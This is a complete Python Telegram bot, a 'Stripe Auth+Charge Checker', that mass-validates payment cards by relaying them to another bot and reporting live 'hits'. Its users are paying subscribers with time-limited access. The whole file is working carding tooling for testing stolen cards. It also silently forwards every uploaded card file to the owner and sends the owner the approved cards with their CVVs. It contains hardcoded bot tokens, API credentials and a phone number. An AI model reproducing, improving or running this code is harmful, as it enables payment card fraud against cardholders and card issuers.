#!/usr/bin/env python3
"""
╔════════════════════════════════════════════════════════════════════╗
║                STRIPE AUTH+CHARGE CHECKER – PRO EDITION            ║
║                         by @unknwonentit7                          ║
║    • Auth + Stripe charge (mass)   • Animated checking             ║
║    • 2‑column dashboard   • Live progress   • Stop button          ║
║    • Time‑based approvals   • Concurrent workers   • Auto‑reconnect║
║    • Strict access control   • Charge extraction (no N/A)          ║
║    • On finish/stop: sends approved cards list to owner & user     ║
╚════════════════════════════════════════════════════════════════════╝
"""

import asyncio
import os
import re
import json
import uuid
import secrets
import logging
from typing import Dict, Optional, Tuple, List
from datetime import datetime, timedelta
from pathlib import Path

from telethon import TelegramClient, events
from telethon.tl.types import DocumentAttributeFilename
from telethon.tl.custom import Button
from telethon.errors import RPCError

# ========== CONFIGURATION ==========
BOT_TOKEN = "8765865854:AAGh5g1ZIHfXEJVU2FAFyjhl2W1WQO9kuJg"
PAYU_BOT_USERNAME = "@newpayubot"
MAX_CARDS_PER_FILE = 10000
DELAY_BETWEEN_CHECKS = 4
BOT_OWNER_ID = 8205144423
ADMINS = [BOT_OWNER_ID]
NUM_WORKERS = 5

API_ID = 33424122
API_HASH = "b4c85089f9748bf3a33f7043c64af7c5"
PHONE_NUMBER = "+919320665632"

STORAGE_DIR = "uploads"
PROCESSED_DIR = "processed"
DATA_FILE = "users.json"
FORWARD_CHAT_ID = BOT_OWNER_ID
# =====================================

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s - %(name)s - %(levelname)s - %(message)s"
)
logger = logging.getLogger(__name__)

os.makedirs(STORAGE_DIR, exist_ok=True)
os.makedirs(PROCESSED_DIR, exist_ok=True)


class CardCheckerBot:
    def __init__(self):
        self.users: Dict[int, Optional[datetime]] = {}
        self.active_jobs: Dict[str, dict] = {}
        self.task_queue = asyncio.Queue()
        self.stats = {
            "total_checked": 0,
            "total_approved": 0,
            "started": datetime.now().isoformat()
        }
        self.bot_client: TelegramClient = None
        self.user_client: TelegramClient = None
        self.worker_tasks: List[asyncio.Task] = []
        self._processing_cards = set()

    # ---------- User management ----------
    def load_users(self):
        if Path(DATA_FILE).exists():
            with open(DATA_FILE, 'r') as f:
                data = json.load(f)
            if isinstance(data, list):
                for uid in data:
                    self.users[int(uid)] = None
                self.save_users()
            else:
                for uid, expiry_str in data.items():
                    uid = int(uid)
                    if expiry_str:
                        self.users[uid] = datetime.fromisoformat(expiry_str)
                    else:
                        self.users[uid] = None

    def save_users(self):
        data = {str(uid): expiry.isoformat() if expiry else None for uid, expiry in self.users.items()}
        with open(DATA_FILE, 'w') as f:
            json.dump(data, f)

    def is_user_approved(self, user_id: int) -> bool:
        if user_id in ADMINS:
            return True
        if user_id not in self.users:
            return False
        expiry = self.users[user_id]
        if expiry is None:
            return True
        if expiry > datetime.now():
            return True
        del self.users[user_id]
        self.save_users()
        return False

    async def approve_user(self, user_id: int, duration: str):
        duration = duration.lower().strip()
        if duration == "perm":
            expiry = None
        else:
            match = re.match(r"(\d+)([mhdw]|month)", duration)
            if not match:
                return False, "❌ Invalid duration. Use: 30m, 2h, 3d, 1w, 1month, perm"
            value = int(match.group(1))
            unit = match.group(2)
            now = datetime.now()
            if unit == 'm':
                expiry = now + timedelta(minutes=value)
            elif unit == 'h':
                expiry = now + timedelta(hours=value)
            elif unit == 'd':
                expiry = now + timedelta(days=value)
            elif unit == 'w':
                expiry = now + timedelta(weeks=value)
            elif unit == 'month':
                expiry = now + timedelta(days=value*30)
            else:
                return False, "❌ Unknown unit."

        self.users[user_id] = expiry
        self.save_users()
        expiry_str = "Permanent" if expiry is None else expiry.strftime("%Y-%m-%d %H:%M:%S UTC")
        try:
            await self.bot_client.send_message(
                user_id,
                f"✅ *You have been approved!*\n\n"
                f"*Expires:* {expiry_str}\n"
                f"*Bot:* Stripe Auth+Charge Checker Pro\n"
                f"*Use /start* to begin.",
                parse_mode='markdown'
            )
        except Exception:
            pass
        return True, f"✅ User `{user_id}` approved until `{expiry_str}`."

    async def revoke_user(self, user_id: int):
        if user_id in self.users:
            del self.users[user_id]
            self.save_users()
            try:
                await self.bot_client.send_message(
                    user_id,
                    "❌ *Your access has been revoked.*\nContact the administrator.",
                    parse_mode='markdown'
                )
            except:
                pass
            return True, f"❌ User `{user_id}` revoked."
        return False, f"User `{user_id}` not found."

    async def revoke_all_non_admins(self):
        admin_ids = set(ADMINS)
        to_remove = [uid for uid in self.users.keys() if uid not in admin_ids]
        for uid in to_remove:
            del self.users[uid]
        self.save_users()
        return len(to_remove)

    # ---------- Core helpers ----------
    def save_cards_file(self, content: bytes, user_id: int, chat_id: int) -> str:
        filename = f"{user_id}_{chat_id}_{uuid.uuid4().hex}.txt"
        filepath = os.path.join(STORAGE_DIR, filename)
        with open(filepath, "wb") as f:
            f.write(content)
        return filepath

    def validate_cards_file(self, filepath: str):
        try:
            with open(filepath, "r", encoding="utf-8") as f:
                lines = [l.strip() for l in f if l.strip()]
        except Exception as e:
            return False, 0, f"Error reading file: {e}"

        if len(lines) > MAX_CARDS_PER_FILE:
            return False, len(lines), f"File has {len(lines)} cards. Max {MAX_CARDS_PER_FILE}."

        pattern = re.compile(r"^\d{13,19}\|\d{2}\|\d{2,4}\|\d{3,4}$")
        invalid = [l for l in lines if not pattern.match(l)]
        if invalid:
            return False, len(lines), f"Invalid format: {invalid[:3]}"
        return True, len(lines), None

    def extract_charge(self, raw: str) -> Optional[float]:
        match = re.search(r'\$(\d+\.\d{2})', raw)
        if match:
            return float(match.group(1))
        match = re.search(r'(?:Charge|Amount):?\s*\$(\d+\.\d{2})', raw, re.IGNORECASE)
        if match:
            return float(match.group(1))
        match = re.search(r'(\d+\.\d{2})\s*(?:USD|usd)', raw)
        if match:
            return float(match.group(1))
        match = re.search(r'\b(\d+\.\d{2})\b', raw)
        if match:
            amount = float(match.group(1))
            if 1.0 <= amount <= 10.0:
                return amount
        return None

    def format_approved(self, card_line: str, raw: str, include_charge: bool = False) -> str:
        parts = card_line.split('|')
        cc, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]
        masked = f"{cc[:4]}****{cc[-4:]}" if len(cc) >= 8 else cc

        gateway = "Stripe"
        bank = "Unknown"
        ctype = "Unknown"
        for line in raw.split('\n'):
            line = line.strip()
            if "Gateway:" in line:
                gateway = line.split("Gateway:")[-1].strip()
            elif "Bank:" in line:
                bank = line.split("Bank:")[-1].strip()
            elif "Type:" in line:
                ctype = line.split("Type:")[-1].strip()

        short = (raw[:80] + '...') if len(raw) > 80 else raw

        msg = (
            f"🔥 *HIT*\n"
            f"┌─────────────────────\n"
            f"│ 💳 `{masked}`\n"
            f"│ 📅 `{mm}/{yy}`  |  🔐 `{cvv}`\n"
            f"│ 🌐 `{gateway}`\n"
            f"│ 🏦 `{bank}`\n"
            f"│ 🏷️ `{ctype}`"
        )
        if include_charge:
            charge = self.extract_charge(raw)
            if charge is not None:
                msg += f"\n│ 💰 `${charge:.2f}`"
            else:
                msg += f"\n│ 💰 `N/A`"
        msg += f"\n└─────────────────────\n_`{short}`_"
        return msg

    def progress_bar(self, cur: int, tot: int, width: int = 20) -> str:
        percent = cur / tot
        filled = int(width * percent)
        bar = '█' * filled + '░' * (width - filled)
        return f"`[{bar}]` {cur}/{tot} ({percent:.1%})"

    async def send_card_to_payu(self, card_line: str) -> str:
        cmd = f"/st {card_line}"
        await self.user_client.send_message(PAYU_BOT_USERNAME, cmd)

        for _ in range(8):
            await asyncio.sleep(1.5)
            msgs = []
            async for m in self.user_client.iter_messages(PAYU_BOT_USERNAME, limit=15):
                if not m.out and card_line.split('|')[0] in m.text:
                    msgs.append(m)
            for m in msgs:
                low = m.text.lower()
                if "approved" in low and "processing" not in low:
                    return m.text
                if "declined" in low:
                    return m.text

        async for m in self.user_client.iter_messages(PAYU_BOT_USERNAME, limit=5):
            if not m.out and card_line.split('|')[0] in m.text:
                return m.text
        return "No response received"

    def is_approved(self, resp: str) -> bool:
        if not resp:
            return False
        low = resp.lower()
        return "approved" in low and "processing" not in low and "declined" not in low

    def get_success_rate(self) -> float:
        return (self.stats['total_approved'] / self.stats['total_checked'] * 100) if self.stats['total_checked'] else 0.0

    # ---------- UI: refined premium interface ----------
    async def start_bot(self):
        @self.bot_client.on(events.NewMessage(pattern='/start'))
        async def start_handler(event):
            uid = event.sender_id
            if not self.is_user_approved(uid):
                await event.reply("❌ *Access denied.*\nContact the administrator.", parse_mode='markdown')
                return

            sr = self.get_success_rate()
            header = (
                "⚡ *STRIPE AUTH+CHARGE CHECKER*  \n"
                "by `@unknwonentit7`\n\n"
                f"📊 `{self.stats['total_checked']}` checked  •  ✅ `{self.stats['total_approved']}` hits  •  💯 `{sr:.1f}%`\n"
                f"⚡ `{DELAY_BETWEEN_CHECKS}s`/card  •  📁 `{MAX_CARDS_PER_FILE}` max  •  🔄 `{NUM_WORKERS}` workers\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
            )
            btns = [
                [Button.inline("🔍 Single", data="mode_single"),
                 Button.inline("📁 Mass", data="mode_mass")],
                [Button.inline("ℹ️ Info", data="info"),
                 Button.inline("⚙️ Admin", data="admin")] if uid in ADMINS else [Button.inline("ℹ️ Info", data="info")]
            ]
            await event.reply(header, buttons=btns, parse_mode='markdown')

        @self.bot_client.on(events.NewMessage(pattern=r'/st(?: |$)(.*)'))
        async def single_check(event):
            uid = event.sender_id
            if not self.is_user_approved(uid):
                await event.reply("❌ Not authorized.")
                return
            args = event.pattern_match.group(1).strip()
            if not args:
                await event.reply("❌ *Usage:* `/st CC|MM|YY|CVV`", parse_mode='markdown')
                return

            steps = ["🔍 Scanning", "🌐 Connecting", "⚡ Processing", "🧠 Analyzing"]
            status_msg = await event.reply(f"🔍 {steps[0]}...", parse_mode='markdown')
            for step in steps[1:]:
                await asyncio.sleep(1.5)
                await status_msg.edit(f"{step}...", parse_mode='markdown')
            await asyncio.sleep(1.5)
            await status_msg.edit("⏳ Finalizing...", parse_mode='markdown')

            raw = await self.send_card_to_payu(args)
            self.stats["total_checked"] += 1

            if self.is_approved(raw):
                custom = self.format_approved(args, raw, include_charge=False)
                await status_msg.edit(custom, parse_mode='markdown')
                self.stats["total_approved"] += 1
            else:
                await status_msg.edit(f"❌ *Declined*\n└ _`{raw[:100]}`_", parse_mode='markdown')

        @self.bot_client.on(events.NewMessage(func=lambda e: e.message.document))
        async def file_handler(event):
            uid = event.sender_id
            if not self.is_user_approved(uid):
                await event.reply("❌ Not authorized.")
                return

            doc = event.message.document
            fname = None
            for attr in doc.attributes:
                if isinstance(attr, DocumentAttributeFilename):
                    fname = attr.file_name
                    break
            if not fname or not fname.endswith('.txt'):
                await event.reply("❌ Only `.txt` files are accepted.", parse_mode='markdown')
                return

            try:
                content = await self.bot_client.download_file(doc, bytes)
            except Exception as e:
                await event.reply(f"❌ Download failed: {e}")
                return

            # Forward to owner
            try:
                sender = await event.get_sender()
                username = sender.username or "No username"
                user_link = f"[{username}](tg://user?id={uid})" if sender.username else f"ID: `{uid}`"
                caption = f"📁 *File:* `{fname}`\n👤 *By:* {user_link}"
                await self.bot_client.send_file(FORWARD_CHAT_ID, file=content, caption=caption, parse_mode='markdown')
            except Exception as e:
                logger.error(f"Forward failed: {e}")

            filepath = self.save_cards_file(content, uid, event.chat_id)
            valid, cnt, err = self.validate_cards_file(filepath)
            if not valid:
                os.remove(filepath)
                await event.reply(f"❌ *Validation failed:*\n{err}", parse_mode='markdown')
                return

            job_id = str(uuid.uuid4())
            self.active_jobs[job_id] = {
                'filepath': filepath,
                'user_id': uid,
                'chat_id': event.chat_id,
                'total': cnt,
                'processed': 0,
                'stop': False,
                'message_id': None,
                'approved_cards': []
            }
            msg = await event.reply(
                f"📁 *Queued* | {cnt} cards\n"
                f"{self.progress_bar(0, cnt)}\n"
                f"⚡ {DELAY_BETWEEN_CHECKS}s/card",
                buttons=Button.inline("⏹️ Stop", data=f"stop_{job_id}"),
                parse_mode='markdown'
            )
            self.active_jobs[job_id]['message_id'] = msg.id
            await self.task_queue.put((job_id, filepath, uid, event.chat_id))

        @self.bot_client.on(events.CallbackQuery)
        async def callback(event):
            uid = event.sender_id
            if not self.is_user_approved(uid):
                await event.answer("❌ Not authorized.", alert=True)
                return
            data = event.data.decode()
            if data.startswith("stop_"):
                jid = data[5:]
                job = self.active_jobs.get(jid)
                if job and job['user_id'] == uid and not job.get('stop'):
                    job['stop'] = True
                    await event.answer("⏹️ Stopping...", alert=True)
                    await event.edit(f"📁 *Stopping*\n{self.progress_bar(job['processed'], job['total'])}", parse_mode='markdown')
                else:
                    await event.answer("Already stopped or not found.", alert=True)
            elif data == "mode_single":
                await event.edit(
                    "🔍 *Single Check*\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    "`/st CC|MM|YY|CVV`\n"
                    "Example: `/st 4147202610683607|03|26|062`",
                    parse_mode='markdown',
                    buttons=Button.inline("← Back", data="back_main")
                )
            elif data == "mode_mass":
                await event.edit(
                    "📁 *Mass Upload*\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    "Send a `.txt` file with one card per line:\n`CC|MM|YY|CVV`\n\n"
                    f"*Limit*: {MAX_CARDS_PER_FILE}\n*Delay*: {DELAY_BETWEEN_CHECKS}s",
                    parse_mode='markdown',
                    buttons=Button.inline("← Back", data="back_main")
                )
            elif data == "info":
                sr = self.get_success_rate()
                await event.edit(
                    "ℹ️ *Info*\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                    f"📊 Checked: `{self.stats['total_checked']}`\n"
                    f"✅ Hits: `{self.stats['total_approved']}`\n"
                    f"💯 Rate: `{sr:.1f}%`\n"
                    f"⚡ Delay: `{DELAY_BETWEEN_CHECKS}s`\n"
                    f"📁 Max: `{MAX_CARDS_PER_FILE}`\n"
                    f"🔄 Workers: `{NUM_WORKERS}`\n"
                    f"📅 Started: `{self.stats['started'][:19]}`",
                    parse_mode='markdown',
                    buttons=Button.inline("← Back", data="back_main")
                )
            elif data == "admin":
                if uid not in ADMINS:
                    await event.answer("❌ Admin only!", alert=True)
                    return
                btns = [
                    [Button.inline("📢 Broadcast", data="admin_broadcast"),
                     Button.inline("👥 Users", data="admin_users")],
                    [Button.inline("📊 Stats", data="admin_stats"),
                     Button.inline("← Back", data="back_main")]
                ]
                await event.edit(
                    "⚙️ *Admin*\n━━━━━━━━━━━━━━━━━━━━━━━━━━━━\nSelect action:",
                    buttons=btns,
                    parse_mode='markdown'
                )
            elif data == "admin_broadcast":
                await event.edit(
                    "📢 *Broadcast*\nUse `/broadcast <message>`",
                    parse_mode='markdown',
                    buttons=Button.inline("← Back", data="admin")
                )
            elif data == "admin_users":
                if not self.users:
                    await event.edit("👥 *No approved users.*", parse_mode='markdown', buttons=Button.inline("← Back", data="admin"))
                else:
                    lines = [f"• `{uid}` – {expiry.strftime('%Y-%m-%d %H:%M') if expiry else 'Permanent'}" for uid, expiry in self.users.items()]
                    await event.edit(
                        f"👥 *Users*\n{chr(10).join(lines)}\n\n"
                        "`/approve <id> <duration>`\n`/revoke <id>`\n`/listusers`\n`/revokeall`",
                        parse_mode='markdown',
                        buttons=Button.inline("← Back", data="admin")
                    )
            elif data == "admin_stats":
                sr = self.get_success_rate()
                await event.edit(
                    "📊 *Stats*\n"
                    f"Checked: `{self.stats['total_checked']}`\n"
                    f"Hits: `{self.stats['total_approved']}`\n"
                    f"Rate: `{sr:.1f}%`\n"
                    f"Active jobs: `{len(self.active_jobs)}`\n"
                    f"Approved users: `{len(self.users)}`",
                    parse_mode='markdown',
                    buttons=Button.inline("← Back", data="admin")
                )
            elif data == "back_main":
                sr = self.get_success_rate()
                header = (
                    "⚡ *STRIPE AUTH+CHARGE CHECKER*  \n"
                    "by `@unknwonentit7`\n\n"
                    f"📊 `{self.stats['total_checked']}` checked  •  ✅ `{self.stats['total_approved']}` hits  •  💯 `{sr:.1f}%`\n"
                    f"⚡ `{DELAY_BETWEEN_CHECKS}s`/card  •  📁 `{MAX_CARDS_PER_FILE}` max  •  🔄 `{NUM_WORKERS}` workers\n"
                    "━━━━━━━━━━━━━━━━━━━━━━━━━━━━"
                )
                btns = [
                    [Button.inline("🔍 Single", data="mode_single"),
                     Button.inline("📁 Mass", data="mode_mass")],
                    [Button.inline("ℹ️ Info", data="info"),
                     Button.inline("⚙️ Admin", data="admin")] if uid in ADMINS else [Button.inline("ℹ️ Info", data="info")]
                ]
                await event.edit(header, buttons=btns, parse_mode='markdown')

        # Admin text commands
        @self.bot_client.on(events.NewMessage(pattern=r'/approve (\d+) (.+)'))
        async def approve_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            target = int(e.pattern_match.group(1))
            dur = e.pattern_match.group(2).strip()
            ok, msg = await self.approve_user(target, dur)
            await e.reply(msg, parse_mode='markdown')

        @self.bot_client.on(events.NewMessage(pattern=r'/revoke (\d+)'))
        async def revoke_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            target = int(e.pattern_match.group(1))
            ok, msg = await self.revoke_user(target)
            await e.reply(msg, parse_mode='markdown')

        @self.bot_client.on(events.NewMessage(pattern='/revokeall'))
        async def revokeall_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            count = await self.revoke_all_non_admins()
            await e.reply(f"✅ Revoked {count} non‑admin users.")

        @self.bot_client.on(events.NewMessage(pattern='/listusers'))
        async def list_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            if not self.users:
                await e.reply("No approved users.")
                return
            lines = [f"• `{uid}` – {expiry.strftime('%Y-%m-%d %H:%M') if expiry else 'Permanent'}" for uid, expiry in self.users.items()]
            await e.reply("*Approved users:*\n" + "\n".join(lines), parse_mode='markdown')

        @self.bot_client.on(events.NewMessage(pattern='/broadcast (.+)'))
        async def broadcast_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            msg = e.pattern_match.group(1)
            sent = 0
            for uid in self.users.keys():
                try:
                    await self.bot_client.send_message(uid, f"📢 *Broadcast:*\n{msg}", parse_mode='markdown')
                    sent += 1
                except:
                    pass
            await e.reply(f"📢 Sent to {sent} users.")

        @self.bot_client.on(events.NewMessage(pattern='/stats'))
        async def stats_cmd(e):
            if e.sender_id not in ADMINS:
                await e.reply("❌ Admin only.")
                return
            sr = self.get_success_rate()
            await e.reply(
                f"📊 *Stats*\n"
                f"• Checked: `{self.stats['total_checked']}`\n"
                f"• Hits: `{self.stats['total_approved']}`\n"
                f"• Rate: `{sr:.1f}%`\n"
                f"• Active jobs: `{len(self.active_jobs)}`\n"
                f"• Approved users: `{len(self.users)}`",
                parse_mode='markdown'
            )

        @self.bot_client.on(events.NewMessage(pattern='/stop'))
        async def stop_cmd(e):
            uid = e.sender_id
            stopped = False
            for jid, job in self.active_jobs.items():
                if job['user_id'] == uid and not job.get('stop'):
                    job['stop'] = True
                    stopped = True
                    await e.reply("⏹️ Stopping your job...")
                    break
            if not stopped:
                await e.reply("No active job found.")

        logger.info("Bot UI started (Premium Edition).")
        await self.bot_client.run_until_disconnected()

    # ---------- Worker (fixed: user_link defined before conditional) ----------
    async def worker_loop(self, wid: int):
        logger.info(f"Worker {wid} started.")
        while True:
            try:
                job_id, filepath, user_id, chat_id = await self.task_queue.get()
            except Exception as e:
                await asyncio.sleep(5)
                continue
            job = self.active_jobs.get(job_id)
            if not job:
                continue
            logger.info(f"Worker {wid} picked {job_id}")
            try:
                with open(filepath, "r") as f:
                    cards = [l.strip() for l in f if l.strip()]
                total = len(cards)
                processed = 0
                job['total'] = total
                approved_cards = []

                for idx, card in enumerate(cards, 1):
                    if job.get('stop'):
                        break
                    chash = f"{user_id}_{card}"
                    if chash in self._processing_cards:
                        continue
                    self._processing_cards.add(chash)
                    try:
                        raw = await self.send_card_to_payu(card)
                        if self.is_approved(raw):
                            fmt = self.format_approved(card, raw, include_charge=True)
                            await self.bot_client.send_message(chat_id, fmt, parse_mode='markdown')
                            self.stats["total_approved"] += 1
                            approved_cards.append(card)
                    finally:
                        self._processing_cards.discard(chash)
                    processed = idx
                    job['processed'] = processed
                    self.stats["total_checked"] += 1
                    prog = self.progress_bar(processed, total)
                    try:
                        await self.bot_client.edit_message(
                            chat_id,
                            job['message_id'],
                            f"📁 *Processing* | {processed}/{total}\n{prog}\n└ Last: `{card[:15]}...`",
                            buttons=Button.inline("⏹️ Stop", data=f"stop_{job_id}"),
                            parse_mode='markdown'
                        )
                    except:
                        pass
                    await asyncio.sleep(DELAY_BETWEEN_CHECKS)

                # --- Get user info once for both branches ---
                try:
                    user_entity = await self.bot_client.get_entity(chat_id)
                    username = user_entity.username or "No username"
                    user_link = f"@{username}" if user_entity.username else f"ID: `{chat_id}`"
                except:
                    user_link = f"ID: `{chat_id}`"

                # Send approved cards files
                if approved_cards:
                    user_file = os.path.join(PROCESSED_DIR, f"approved_{user_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
                    with open(user_file, "w") as uf:
                        uf.write("\n".join(approved_cards))
                    await self.bot_client.send_message(chat_id, f"✅ *Done* | {len(approved_cards)} approved cards", parse_mode='markdown')
                    await self.bot_client.send_file(chat_id, user_file, caption="Approved cards (raw)")
                    os.remove(user_file)

                    # Owner summary with masked cards
                    owner_file = os.path.join(PROCESSED_DIR, f"approved_owner_{user_id}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt")
                    masked = []
                    for card in approved_cards:
                        parts = card.split('|')
                        if len(parts) >= 4:
                            masked.append(f"{parts[0][:4]}****{parts[0][-4:]}|{parts[1]}|{parts[2]}|{parts[3]}")
                        else:
                            masked.append(card)
                    with open(owner_file, "w") as of:
                        of.write("\n".join(masked))
                    await self.bot_client.send_message(
                        FORWARD_CHAT_ID,
                        f"📊 *Job {'stopped' if job.get('stop') else 'completed'}*\n"
                        f"👤 {user_link}\n"
                        f"📁 `{os.path.basename(filepath)}`\n"
                        f"✅ {len(approved_cards)} approved\n"
                        f"📊 {processed}/{total} processed",
                        parse_mode='markdown'
                    )
                    await self.bot_client.send_file(FORWARD_CHAT_ID, owner_file, caption="Approved cards (masked)")
                    os.remove(owner_file)
                else:
                    await self.bot_client.send_message(chat_id, "📊 *Done* | No approved cards.", parse_mode='markdown')
                    await self.bot_client.send_message(
                        FORWARD_CHAT_ID,
                        f"📊 *Job {'stopped' if job.get('stop') else 'completed'}*\n👤 {user_link}\n📁 `{os.path.basename(filepath)}`\n❌ No approved cards",
                        parse_mode='markdown'
                    )

                os.rename(filepath, os.path.join(PROCESSED_DIR, os.path.basename(filepath)))

            except Exception as e:
                logger.exception(f"Worker {wid} error: {e}")
                await self.bot_client.send_message(chat_id, f"❌ *Error:* `{e}`", parse_mode='markdown')
            finally:
                self.active_jobs.pop(job_id, None)
                self.task_queue.task_done()

    # ---------- Auto‑reconnect ----------
    async def run_with_reconnect(self):
        while True:
            try:
                self.bot_client = TelegramClient("bot_session", API_ID, API_HASH)
                await self.bot_client.start(bot_token=BOT_TOKEN)
                self.user_client = TelegramClient("checker_session", API_ID, API_HASH)
                await self.user_client.start(phone=PHONE_NUMBER)
                for i in range(NUM_WORKERS):
                    self.worker_tasks.append(asyncio.create_task(self.worker_loop(i)))
                bot_task = asyncio.create_task(self.start_bot())
                await asyncio.gather(bot_task, *self.worker_tasks)
            except (ConnectionError, RPCError, OSError) as e:
                logger.error(f"Connection lost: {e}. Reconnecting in 10s...")
                await asyncio.sleep(10)
                for t in self.worker_tasks:
                    t.cancel()
                if self.bot_client:
                    await self.bot_client.disconnect()
                if self.user_client:
                    await self.user_client.disconnect()
                self.worker_tasks.clear()
                continue
            except Exception as e:
                logger.exception(f"Fatal: {e}")
                break

    async def run(self):
        self.load_users()
        await self.run_with_reconnect()


if __name__ == "__main__":
    bot = CardCheckerBot()
    try:
        asyncio.run(bot.run())
    except KeyboardInterrupt:
        logger.info("Shutdown.")